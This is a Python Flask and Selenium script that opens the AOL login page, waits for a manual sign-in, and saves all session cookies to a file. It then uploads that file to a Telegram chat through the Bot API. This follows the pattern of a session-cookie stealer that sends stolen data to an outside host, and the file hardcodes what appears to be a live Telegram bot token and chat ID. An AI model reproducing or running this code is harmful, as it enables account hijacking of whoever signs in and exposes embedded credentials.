import json
import os
import queue
import threading
import time
from flask import Flask, render_template, Response, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service as ChromeService
from selenium.webdriver.common.by import By
import requests

# === CONFIG ===
BOT_TOKEN   = "7370130748:AAFlYgPpt033Gt13L2z8Ve9heP61YE4meLE"      # Telegram bot token from @BotFather
CHAT_ID     = "7433211820"        # Your Telegram user/chat ID
COOKIE_FILE = "aol_cookies.txt"
LOGIN_URL   = "https://login.aol.com/"
LOGIN_WAIT_SECONDS = 60             # Adjust if you need more/less time to login

# === Flask app + status bus ===
app = Flask(__name__)
status_bus = queue.Queue()          # simple global bus for status messages
run_lock = threading.Lock()         # prevent concurrent runs

def status(msg: str):
    """Push a status message to the SSE stream."""
    ts = time.strftime("%H:%M:%S")
    status_bus.put(f"[{ts}] {msg}")
    print(msg)

def send_file_to_telegram(filepath: str):
    """Send a local file to Telegram via Bot API using requests."""
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    with open(filepath, "rb") as f:
        files = {"document": (os.path.basename(filepath), f)}
        data = {"chat_id": CHAT_ID, "caption": "AOL cookie export"}
        r = requests.post(url, data=data, files=files, timeout=60)
    r.raise_for_status()

def export_and_send():
    """Main workflow: open AOL, wait for manual login, save cookies, send to Telegram."""
    try:
        status("Launching browser…")
        # Launch Chrome; if you prefer Firefox, swap to webdriver.Firefox()
        driver = webdriver.Chrome(service=ChromeService())
        driver.get(LOGIN_URL)
        status("Browser opened at AOL login. Please sign in manually.")

        # Optional: you can wait until URL changes or an element appears.
        for i in range(LOGIN_WAIT_SECONDS, 0, -1):
            status(f"Waiting for login… ({i}s)")
            time.sleep(1)

        status("Collecting cookies…")
        cookies = driver.get_cookies()
        with open(COOKIE_FILE, "w", encoding="utf-8") as f:
            json.dump(cookies, f, indent=2)
        status(f"Cookies saved to {COOKIE_FILE}")

        driver.quit()
        status("Browser closed.")

        status("Sending file to Telegram…")
        send_file_to_telegram(COOKIE_FILE)
        status("✅ File sent to Telegram successfully.")
    except Exception as e:
        status(f"❌ Error: {e}")
    finally:
        # Signal completion for UI logic if needed
        status("__DONE__")

@app.route("/")
def index():
    return render_template("index.html")

@app.route("/run", methods=["POST"])
def run():
    if not BOT_TOKEN or not CHAT_ID or "YOUR_BOT_TOKEN" in BOT_TOKEN or "YOUR_CHAT_ID" in CHAT_ID:
        return jsonify({"ok": False, "error": "Configure BOT_TOKEN and CHAT_ID in app.py"}), 400

    if not run_lock.acquire(blocking=False):
        return jsonify({"ok": False, "error": "A run is already in progress."}), 409

    # Clear any stale messages so the next run gets fresh status
    while not status_bus.empty():
        try:
            status_bus.get_nowait()
        except queue.Empty:
            break

    # Kick off worker thread
    t = threading.Thread(target=lambda: (export_and_send(), run_lock.release()), daemon=True)
    t.start()
    return jsonify({"ok": True})

@app.route("/events")
def events():
    """SSE endpoint that streams status messages to the browser."""
    def stream():
        # Heartbeat & message stream
        while True:
            try:
                msg = status_bus.get(timeout=15)
                yield f"data: {msg}\n\n"
                if msg == "__DONE__":
                    # Send one last heartbeat then end
                    yield f"data: Run complete.\n\n"
                    break
            except queue.Empty:
                # Heartbeat to keep connection alive
                yield "data: …\n\n"

    headers = {
        "Content-Type": "text/event-stream",
        "Cache-Control": "no-cache",
        "Connection": "keep-alive",
    }
    return Response(stream(), headers=headers)

if __name__ == "__main__":
    # Tip: set host="0.0.0.0" if you want to access from another device on your LAN
    app.run(debug=True)
